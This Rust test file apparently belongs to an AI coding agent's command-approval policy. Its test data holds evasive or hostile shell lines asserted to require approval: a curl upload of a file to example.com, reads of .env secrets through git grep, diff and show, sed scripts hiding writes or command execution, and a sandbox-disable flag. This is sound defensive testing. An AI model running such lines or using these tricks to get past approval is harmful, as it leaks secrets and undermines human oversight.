            ("cd '{WT}' && f=README.md; cat \"$f\"", "fs.read", false),
            ("cd '{WT}' && f=README.md && cat \"$f\"", "fs.read", false),
            (
                "cd '{WT}' && f='{WT}/README.md'; cat \"$f\"",
                "fs.read",
                false,
            ),
            // A short id of the run's own commit, and a patch diff with no diff program set.
            (
                "cd '{WT}' && git diff {SHA8} -- test/a.test.js",
                "fs.read",
                false,
            ),
            (
                "cd '{WT}' && git mv -f test/a.test.js test/b.test.js",
                "fs.write",
                false,
            ),
            (
                "comm -13 \"$TMPDIR/now.txt\" \"$TMPDIR/old.txt\"",
                "fs.read",
                false,
            ),
            (
                "cd '{WT}' && sed -n -e '1p\n3p' README.md",
                "fs.read",
                false,
            ),
        ],
    );
    // Read-only turn: a patch diff of the run's commit after a glob grep.
    table(
        &run,
        &run.policy(CHECKS),
        &[(
            "cd '{WT}' && grep -nE \"skip|todo\" test/*.js; git diff {SHA} -- test/a.test.js",
            "fs.read",
            false,
        )],
    );
}

/// A short id names whatever git resolves it to: a branch named like the short id wins over
/// the id, so `git diff <short>` names the branch's commit. A commit in `HEAD`'s history is
/// read like any other read (owner's rule, gridcalc v0.1.54: reads are level 0); a branch off
/// that history is not the run's, and it is held, as is a secret file on it.
#[test]
fn a_branch_named_like_a_short_id_is_read_as_that_commit() {
    let run = Run::new("shortref");
    let edits = ReadPolicy {
        worktree_edits: true,
        ..run.policy(CHECKS)
    };
    let line = run.fill("cd '{WT}' && git diff {SHA8} -- README.md");
    assert_eq!(
        run.decide(&edits, &bash(&line)),
        ("fs.read".to_owned(), false)
    );
    git(&run.project, &["checkout", "-q", "-b", "side", &run.first]);
    std::fs::write(run.project.join("README.md"), "other\n").unwrap();
    std::fs::write(run.project.join(".env"), "API_KEY=x\n").unwrap();
    git(&run.project, &["add", "-f", ".env"]);
    git(&run.project, &["commit", "-qam", "outside the run"]);
    git(&run.project, &["branch", &run.base[..8], "side"]);
    // The name now resolves to `side`'s commit, off `HEAD`'s history and not a checkpoint:
    // not the run's history, so it is held (as #660 holds it), secret or not.
    for policy in [&edits, &run.policy(CHECKS)] {
        assert!(run.decide(policy, &bash(&line)).1, "{line}");
        let env_diff = run.fill("cd '{WT}' && git diff {SHA8} -- .env");
        assert!(run.decide(policy, &bash(&env_diff)).1, "{env_diff}");
        let blob = run.fill("cd '{WT}' && git show {SHA8}:.env");
        assert!(run.decide(policy, &bash(&blob)).1, "{blob}");
    }
}

/// `git grep -c` (or `-l`, `-q`) answers, pattern by pattern, what a file holds: it never runs
/// on its own at a secret file, by path, by `REV:path`, by a blob id, or at a commit or an index
/// that holds one (review r1 of #665).
#[test]
fn git_grep_never_searches_a_secret_file() {
    let run = Run::new("grepsecret");
    let policy = run.policy(CHECKS);
    let at = |line: &str| run.decide(&policy, &bash(&run.fill(&format!("cd '{{WT}}' && {line}"))));
    // No secret in the commit or the index: a count runs.
    for line in [
        "git grep -c sk-a HEAD",
        "git grep -c -e sk-a HEAD -- src",
        "git grep -l x",
    ] {
        assert_eq!(at(line), ("git.read".to_owned(), false), "{line}");
    }
    std::fs::write(run.worktree.join(".env"), "API_KEY=abc\n").unwrap();
    git(&run.worktree, &["add", "-f", ".env"]);
    git(&run.worktree, &["commit", "-qm", "with a secret"]);
    let blob = git(&run.worktree, &["rev-parse", "HEAD:.env"])
        .trim()
        .to_owned();
    let tree = git(&run.worktree, &["rev-parse", "HEAD^{tree}"])
        .trim()
        .to_owned();
    for line in [
        "git grep -c -e 'API_KEY=a' HEAD:.env".to_owned(),
        "git grep -c 'API_KEY=a' .env".to_owned(),
        "git grep -c 'API_KEY=a' -- .env".to_owned(),
        "git grep -c 'sk-a' HEAD".to_owned(),
        "git grep -l -e x HEAD".to_owned(),
        "git grep -c sk-a".to_owned(),
        "git grep -c --cached sk-a".to_owned(),
        "git grep -cF -- sk-a HEAD".to_owned(),
        format!("git grep -c -e x {blob}"),
        format!("git grep -c x {tree}"),
    ] {
        assert!(at(&line).1, "{line}: {:?}", at(&line));
    }
    // Paths named and checked keep a search clear of the secret.
    for line in [
        "git grep -c sk-a HEAD -- src",
        "git grep -c -e sk-a -- src test",
    ] {
        assert_eq!(at(line), ("git.read".to_owned(), false), "{line}");
    }
}

/// What still asks on purpose, next to the tabby rows that now run.
#[test]
fn tabby_currency_must_ask_lines_still_ask() {
    let run = Run::new("tabbyask");
    let tree = git(&run.worktree, &["rev-parse", "HEAD^{tree}"])
        .trim()
        .to_owned();
    let edits = ReadPolicy {
        worktree_edits: true,
        ..run.policy(CHECKS)
    };
    let sandboxed = ReadPolicy {
        sandbox_verified: true,
        ..edits.clone()
    };
    for (policy, line) in [
        // Code that is not the confirmed check, before a read of what it wrote: floored with no
        // sandbox. Inside the verified macOS/Linux sandbox it runs (owner's rule, gridcalc
        // v0.1.54; see `the_floor_is_off_only_inside_the_verified_sandbox`).
        (
            &edits,
            "node scripts/x.mjs > \"$TMPDIR/x.txt\" 2>&1; grep -c ok \"$TMPDIR/x.txt\"",
        ),
        // The check writing outside the run.
        (
            &sandboxed,
            "npm test > /tmp/x.txt 2>&1; grep -c ok \"$TMPDIR/x.txt\"",
        ),
        // H17: code that ran before a read.
        (&edits, "node --test; cat README.md"),
        (&edits, "node -e 'require(1)'; cat README.md"),
        // Substitutions.
        (&edits, "cat \"$(echo README.md)\""),
        // A `cd` that may fail: the assignment after it may not run, so `$f` is unknown.
        (&edits, "cd '{WT}/missing' && f=README.md; cat \"$f\""),
        (&edits, "false && f=README.md; cat \"$f\""),
        (&edits, "f=README.md | true; cat \"$f\""),
        // A short id names any commit of the project's own history (a read, owner's rule), or
        // no object at all (git refuses it): both run. A blob or tree id still asks.
        (&edits, "git diff {TREE} -- README.md"),
        // A patch diff that turns a diff program on, or writes a file.
        (&edits, "git diff --ext-diff {SHA} -- README.md"),
        (&edits, "git diff --output=x {SHA}"),
        // `git mv` out of the project.
        (&edits, "git mv README.md /tmp/README.md"),
        // A multi-line sed that writes or runs, also hidden after a comment or across a
        // continued substitution.
        (&edits, "sed -n -e '1p\nw out.txt' README.md"),
        (&edits, "sed -e '#c\nw out.txt' README.md"),
        (&edits, "sed -n -e '1p\n#c\nw out.txt' README.md"),
        (&edits, "sed -e 's/a/b\\\nc/w out.txt' README.md"),
        (&edits, "sed -e '1p\ne date' README.md"),
    ] {
        let line = run
            .fill(line)
            .replace("{SHA6}", &run.base[..6])
            .replace("{TREE}", &tree)
            .replace("\\n", "\n");
        let (action, asks) = run.decide(policy, &bash(&line));
        assert!(asks, "{line}: {action}");
    }
    // A process substitution is read (#584): `$TMPDIR` is the scratch folder, never a write
    // outside. Its pipe (`/dev/fd/63`) carries only what its part read (gridcalc v0.1.54), so
    // with no sandbox the line asks for the read after the check's write (write-then-read).
    let line = "npm test > \"$TMPDIR/ref.txt\" 2>&1; grep -v -f <(grep -B0 \"\" /dev/null) \"$TMPDIR/ref.txt\"";
    assert_eq!(
        run.decide(&edits, &bash(line)),
        ("shell.run".to_owned(), true)
    );
    // The person's question is never an approval a dial answers.
    let ask = ApprovalRequest {
        request_id: "q".into(),
        tool_name: "AskUserQuestion".into(),
        input: json!({ "questions": [{ "question": "Which?", "options": [] }] }),
        tool_use_id: None,
        suggestions: None,
        tool_set: None,
    };
    assert!(run.decide(&edits, &ask).1);
    // `dangerouslyDisableSandbox` is stripped before execution and never honoured, so it runs
    // as the read command it carries; extra permissions still ask.
    let off = ApprovalRequest {
        input: json!({ "command": run.fill("cd '{WT}' && f=README.md; cat \"$f\""), SANDBOX_OFF_FLAG: true }),
        ..bash("")
    };
    assert!(!run.decide(&sandboxed, &off).1);
    let perms = ApprovalRequest {
        input: json!({ "command": run.fill("cd '{WT}' && f=README.md; cat \"$f\""), "additionalPermissions": { "network": true } }),
        ..bash("")
    };
    assert!(run.decide(&sandboxed, &perms).1);
}

/// Two read-only lines from the v0.1.44 benchmark that asked as `shell.opaque` (101), each
/// with its twins that must still ask.
#[test]
fn the_v0144_opaque_read_lines_run_and_their_twins_ask() {
    let run = Run::new("opaque");
    std::fs::write(run.scratch.join("red-run.txt"), "\u{2716} ac5_cross\n").unwrap();
    let edits = ReadPolicy {
        worktree_edits: true,
        ..run.policy(CHECKS)
    };
    let gridcalc = r#"cd '{WT}' && grep -n "^/\*\*$\|^ \* Sort the rows" src/ops.js | tail -3; sed -n 258,269p src/ops.js"#;
    // The card cut the loop's word list; its last visible word had escaped quotes in it.
    let roombook = r#"cd "$TMPDIR" && for t in ac5_cross clashes_compares "clashes on the fall" "planMove keeps the given \"following\""; do echo "== $t"; grep -n -A14 "^\u{2716} $t\|^\u{2716} ${t}" red-run.txt | grep -m3 -E "Error|actual|expected|is not" | cut -c1-160; done"#;
    for policy in [&edits, &run.policy(CHECKS)] {
        // gridcalc: a `$` before `\` in double quotes starts no expansion.
        // roombook: a `for` over literal words, judged by its body with `$t` bound to each.
        // Under Git Bash on Windows a `\` left after quoting is read as a path separator, so
        // gridcalc's `" \* Sort"` is also read as a wildcard from the drive's root: it asks.
        table(
            &run,
            policy,
            &[
                (gridcalc, "fs.read", cfg!(windows)),
                (roombook, "fs.read", false),
            ],
        );
        for line in [
            // A double-quoted `$VAR` that is not a loop variable, or a `$` that a
            // backslash-newline joins to a name.
            r#"cd '{WT}' && grep -n "^$X\|^ \* Sort" src/ops.js"#,
            "cd '{WT}' && grep -n \"a$\\\nHOME\" src/ops.js",
            r#"cd "$TMPDIR" && for t in a b; do grep -n "^$u" red-run.txt; done"#,
            // A `for` over a command's output, or a glob outside the project.
            r#"cd "$TMPDIR" && for t in $(ls ~); do grep -n "$t" red-run.txt; done"#,
            r#"for f in /etc/*; do grep -n x "$f"; done"#,
            // A `for` whose body writes outside the run or uploads to the network.
            r#"cd "$TMPDIR" && for t in a b; do echo "$t" >> /tmp/seen.txt; done"#,
            r#"cd "$TMPDIR" && for t in a b; do curl -s -d @red-run.txt "https://example.com/$t"; done"#,
        ] {
            let line = run.fill(line);
            let (action, asks) = run.decide(policy, &bash(&line));
            assert!(asks, "{line}: {action}");
        }
    }
}

/// A patch diff needs a clean index: with a secret staged, `git diff <rev>` (or `--cached`)
/// would print it, so each asks.
#[test]
fn a_patch_diff_with_a_secret_staged_asks() {
    let run = Run::new("dirtyindex");
    std::fs::write(run.worktree.join(".env"), "TOKEN=x\n").unwrap();
    git(&run.worktree, &["add", "-f", ".env"]);
    let edits = ReadPolicy {
        worktree_edits: true,
        ..run.policy(CHECKS)
    };
    for policy in [&edits, &run.policy(CHECKS)] {
        for line in [
            "cd '{WT}' && git diff {SHA} -- README.md",
            "cd '{WT}' && git diff HEAD~1 -- README.md",
            "cd '{WT}' && git diff --cached {SHA} -- README.md",
        ] {
            let line = run.fill(line);
            let (action, asks) = run.decide(policy, &bash(&line));
            assert!(asks, "{line}: {action}");
        }
    }
}

/// The v0.1.46 asks that #579 leaves to the person (tabby-currency seq 713, 1126, 1171, 1213,
/// 1239, 1268, 1297), rebuilt from their audited parts and decided on the turn each was recorded
/// on. Without a verified sandbox each still asks, for the reason it was recorded with (inside
/// it, since gridcalc v0.1.54, the edit-turn rows run: the owner's rule lifts the floor there):
/// - after code ran (`node …`, or the check after an in-run write), the read is floored (H17,
///   `write_then_read`);
/// - after a move (`git mv`, `mv`), likewise (`write_then_read`);
/// - on a read-only turn, project code (`node …`) asks on its own.
#[test]
fn the_v0146_asks_left_after_579_still_ask_for_their_recorded_reason() {
    let run = Run::new("left579");
    let ro = ReadPolicy {
        sandbox_verified: true,
        ..run.policy(&[&["npm", "test"], &["npm", "run", "lint"]])
    };
    let edits = ReadPolicy {
        worktree_edits: true,
        ..ro.clone()
    };
    let t = "\"$TMPDIR/t.txt\"";
    let check = format!("npm test > {t} 2>&1; grep -c '^ok' {t}; grep -c '^not ok' {t}");
    let rows: [(&str, &ReadPolicy, String, bool); 7] = [
        (
            "1126",
            &edits,
            format!("cd '{{WT}}' && npm run lint 2>&1 | tail -5; node scripts/check.mjs | grep -c ok | head -1; {check}"),
            true,
        ),
        (
            "1171",
            &edits,
            format!("cd '{{WT}}' && sed -i 's/x/y/' src/ops.js && sed -n 1,3p src/ops.js; npm run lint 2>&1 | tail -3; {check}"),
            true,
        ),
        (
            "1213",
            &edits,
            format!("cd '{{WT}}' && grep -n x src/ops.js; node --check src/ops.js; node scripts/check.mjs | head -3; {check}; node scripts/check.mjs | grep -c ok"),
            true,
        ),
        (
            "1239",
            &edits,
            format!("cd '{{WT}}' && npm run lint 2>&1 | tail -3; node scripts/check.mjs | grep -c ok; {check}"),
            true,
        ),
        (
            "1268",
            &ro,
            "cd '{WT}' && ls src | head -3; grep -n x src/ops.js; npm run lint 2>&1 | tail -3; node scripts/check.mjs | grep -c ok".to_owned(),
            false,
        ),
        (
            "1297",
            &ro,
            "cd '{WT}' && git diff --stat --no-ext-diff; git status --short; node scripts/check.mjs | grep -c ok; grep -c x src/ops.js".to_owned(),
            true,
        ),
        (
            "713",
            &edits,
            "cd '{WT}' && git mv src/time.js src/clock.js; mv test/b.test.js test/clock.test.js; ls src; grep -n x src/clock.js".to_owned(),
            true,
        ),
    ];
    // Owner's rule (gridcalc v0.1.54, docs/spec/SHELL-WRITE-THEN-READ.md): inside the verified
    // macOS/Linux sandbox the write-then-read floor is gone. The edit-turn rows, which H17 alone
    // raised, run there; they keep their recorded reason with no sandbox, checked below. The
    // read-only rows still ask, for project code out of the step's scope.
    let sandbox_lifts_floor = cfg!(any(target_os = "macos", target_os = "linux"));
    let ro_unsandboxed = ReadPolicy {
        sandbox_verified: false,
        ..ro.clone()
    };
    let edits_unsandboxed = ReadPolicy {
        sandbox_verified: false,
        ..edits.clone()
    };
    for (seq, sandboxed, line, floored) in rows {
        let req = bash(&run.fill(&line));
        let runs_sandboxed = sandboxed.worktree_edits && sandbox_lifts_floor;
        assert_eq!(
            !run.decide(sandboxed, &req).1,
            runs_sandboxed,
            "seq {seq} sandboxed: {line}"
        );
        let unsandboxed = if sandboxed.worktree_edits {
            &edits_unsandboxed
        } else {
            &ro_unsandboxed
        };
        assert!(run.decide(unsandboxed, &req).1, "seq {seq} runs: {line}");
        if runs_sandboxed {
            // With no sandbox the project code before the read asks on its own (`no_sandbox`);
            // the recorded H17 reason was the sandbox's, which is lifted.
            continue;
        }
        let policy = sandboxed;
        let floored = floored && !sandbox_lifts_floor;
        let d = policy.classify_decision("", "", Some(&run.worktree), &req);
        let h17 = d
            .action
            .parts
            .iter()
            .any(|p| p.raised_by.as_deref() == Some("write_then_read"));
        assert_eq!(h17, floored, "seq {seq}: {:?}", d.action.parts);
        // The recorded reason is the one that asks, and nothing else would: on a read-only
        // turn, project code is out of scope; on an edit turn, H17 alone raises the line.
        let (reason, out_of_scope) = if policy.worktree_edits {
            (AskReason::WriteThenRead, false)
        } else {
            (AskReason::ReadOnlyStep, true)
        };
        assert_eq!(
            policy.baseline(Some(&run.worktree), &req),
            Baseline::Ask(Some(reason)),
            "seq {seq}: {:?}",
            d.action
        );
        assert_eq!(d.action.primary.out_of_scope, out_of_scope, "seq {seq}");
        if policy.worktree_edits {
            for p in &d.action.parts {
                if p.raised_by.as_deref() != Some("write_then_read") {
                    assert!(p.level <= 75, "seq {seq}: part below the floor asks: {p:?}");
                }
            }
        }
    }
}

/// Owner's rule (gridcalc v0.1.54): code that is not the confirmed check, then a read of what it
/// wrote into the run's scratch folder, runs inside the verified macOS/Linux sandbox and asks
/// without one.
#[test]
fn the_floor_is_off_only_inside_the_verified_sandbox() {
    let run = Run::new("flooroff");
    let edits = ReadPolicy {
        worktree_edits: true,
        ..run.policy(CHECKS)
    };
    let sandboxed = ReadPolicy {
        sandbox_verified: true,
        ..edits.clone()
    };
    let line = "node scripts/x.mjs > \"$TMPDIR/x.txt\" 2>&1; grep -c ok \"$TMPDIR/x.txt\"";
    assert!(run.decide(&edits, &bash(line)).1, "{line}");
    let (action, asks) = run.decide(&sandboxed, &bash(line));
    assert_eq!(
        asks,
        !cfg!(any(target_os = "macos", target_os = "linux")),
        "{line}: {action}"
    );
}

/// Reading the history starts no program: a field, an option or a command that checks a
/// signature asks, whatever the repository's settings say.
#[test]
fn a_history_read_that_checks_signatures_asks() {
    let run = Run::new("history-fields");
    let policy = run.policy(CHECKS);
    let asks = |line: &str| run.decide(&policy, &bash(&run.fill(line))).1;
    let wrong: Vec<&str> = [
        "git log -1 --format='%G?'",
        "git log -1 --format='%h %+GS'",
        "git log -1 --format='%-GK'",
        "git log -1 --format='% GF'",
        "git log -1 --format='%<(9)%GP'",
        "git log -1 --format='%%%GT'",
        "git log -1 --pretty='format:%GG'",
        "git log -1 --stat --format=\"%G?\"",
        "git show -s --format='%G?' HEAD",
        "git reflog -1 --format='%G?'",
        "git reflog show -1 --format='%G?'",
        "git rev-list -1 --format='%G?' HEAD",
        "git diff-tree -s --format='%G?' HEAD",
        "git shortlog -1 --format='%G?' HEAD",
        "git log -1 --show-signature",
        "git show -s --show-signature HEAD",
        "git for-each-ref --format='%(signature)'",
        "git for-each-ref --format='%(refname) %(signature:grade)'",
        "git for-each-ref --sort=signature:grade",
        "git for-each-ref --sort -signature:grade",
        "git branch --format='%(signature:grade)'",
        "git branch --sort=-signature:grade",
        "git tag -v v1",
        "git tag --verify v1",
        "git verify-tag v1",
        "git verify-commit HEAD",
        "f='%G?'; git log -1 --format=\"$f\"",
        "for f in '%G?'; do git log -1 --format=\"$f\"; done",
        "git log -1 --format=\"$(echo %G?)\"",
        "git --no-pager log -1 --format='%G?'",
        "ls && git log -1 --format='%G?' | head -1",
    ]
    .into_iter()
    .filter(|line| !asks(line))
    .collect();
    assert!(wrong.is_empty(), "{wrong:#?}");
    for line in [
        "git log -1 --format='%h %s 100%%G'",
        "git log --format='%H %an' {FIRST}..{SHA}",
        "git for-each-ref --format='%(refname) %(contents:signature)'",
        "git for-each-ref --sort=-committerdate",
        // The same letters where they are no format.
        "git log -1 --date=format:%G-%V",
        "git log -1 --format='%h %ad' --date=format:%G-%V",
        "git grep -c '%GOPATH%'",
        "git grep -l -e '%GOPATH%' HEAD",
        "git log -1 --oneline -- 'docs/%GS.md'",
    ] {
        assert!(!asks(line), "{line}");
    }
    // A commit's message is no format either: the same rule as for any other message.
    let commit = |text: &str| run.decide(&policy, &bash(&format!("git commit -m '{text}'")));
    assert_eq!(
        commit("Handle %GITHUB_TOKEN%"),
        commit("Handle the token"),
        "the message changed the answer"
    );
}

/// The same when only the settings ask for it: a repository that names its own program and has
/// plain reads check signatures. One of the two alone changes nothing.
#[test]
fn settings_that_check_signatures_make_a_history_read_ask() {
    let reads = [
        "git log -1",
        "git log --stat -1",
        "git log -1 --format='%H'",
        "git show --stat HEAD",
    ];
    let program = ("gpg.program", "/bin/false");
    for (n, (settings, held)) in [
        (vec![program], false),
        (vec![("log.showSignature", "true")], false),
        (vec![program, ("log.showSignature", "false")], false),
        (vec![program, ("pretty.mine", "%h")], false),
        (vec![program, ("log.showSignature", "true")], true),
        (vec![program, ("format.pretty", "%h %G?")], true),
        (vec![program, ("pretty.mine", "%G?")], true),
        (
            vec![
                ("gpg.ssh.program", "/bin/false"),
                ("log.showSignature", "true"),
            ],
            true,
        ),
    ]
    .into_iter()
    .enumerate()
    {
        let run = Run::new(&format!("history-settings-{n}"));
        for (key, value) in &settings {
            git(&run.worktree, &["config", key, value]);
        }
        let policy = run.policy(CHECKS);
        for line in reads {
            assert_eq!(
                run.decide(&policy, &bash(line)).1,
                held,
                "{line}: {settings:?}"
            );
        }
    }
}

/// Settings the repository's own config includes, and those of the worktree's own config,
/// count like its own.
#[test]
fn included_and_worktree_settings_count_as_the_repositorys_own() {
    const BOTH: &str = "[gpg]\n\tprogram = /bin/false\n[log]\n\tshowSignature = true\n";
    for (n, (setup, held)) in [
        (vec!["include.path"], true),
        (vec!["includeIf.gitdir:**.path"], true),
        (vec!["includeIf.gitdir:/no/such/folder/.path"], false),
        (vec!["--worktree"], true),
    ]
    .into_iter()
    .enumerate()
    {
        let run = Run::new(&format!("history-includes-{n}"));
        let extra = run.scratch.join("extra.gitconfig");
        if setup == ["--worktree"] {
            git(
                &run.worktree,
                &["config", "extensions.worktreeConfig", "true"],
            );
            for (key, value) in [("gpg.program", "/bin/false"), ("log.showSignature", "true")] {
                git(&run.worktree, &["config", "--worktree", key, value]);
            }
        } else {
            std::fs::write(&extra, BOTH).unwrap();
            let extra = extra.to_str().unwrap().replace('\\', "/");
            git(&run.worktree, &["config", setup[0], &extra]);
        }
        let asks = |line: &str| run.decide(&run.policy(CHECKS), &bash(line)).1;
        assert_eq!(asks("git log -1 --stat"), held, "{setup:?}");
    }
}
